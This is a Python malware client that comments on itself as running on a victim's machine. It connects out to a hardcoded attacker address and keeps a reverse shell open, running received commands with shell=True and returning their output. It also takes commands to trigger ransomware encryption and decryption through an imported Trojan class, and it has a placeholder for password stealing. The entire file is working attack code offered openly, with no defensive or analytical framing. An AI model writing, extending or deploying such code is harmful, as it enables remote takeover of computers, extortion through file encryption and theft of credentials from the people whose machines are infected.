import socket
import subprocess
import os
from ransomware import Trojan

# Client acts as the malware on the victim's machine
ATTACKER_IP = "192.168.1.114"
ATTACKER_PORT = 1234

with socket.socket() as soc:
    try:
        soc.connect((ATTACKER_IP, ATTACKER_PORT))  # Connect to the attacker
        trojan = Trojan(ATTACKER_IP, ATTACKER_PORT)
        while True:
            # Wait for a command from the attacker
            command = soc.recv(256).decode()
            if command.lower() == "q":
                break 
            if command == "encrypt":
                trojan.execute_encryption()
                pass
            elif command == "decrypt":
                trojan.execute_decryption()
            elif command == "steal passwords":
                #run password_stealing
                pass

            if command[:2] == "cd" and len(command) > 2:
                try:
                    os.chdir(command[3:])  # Change directory
                    result = os.getcwd()
                except FileNotFoundError as e:
                    result = str(e)
                soc.send(result.encode())
                continue
            # Execute the command
            process = subprocess.run(
                command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE
            )
            # Send back the output or errors
            result = process.stdout + process.stderr
            soc.send(result or b"No output")
    except Exception as e:
        print(f"Error: {e}")
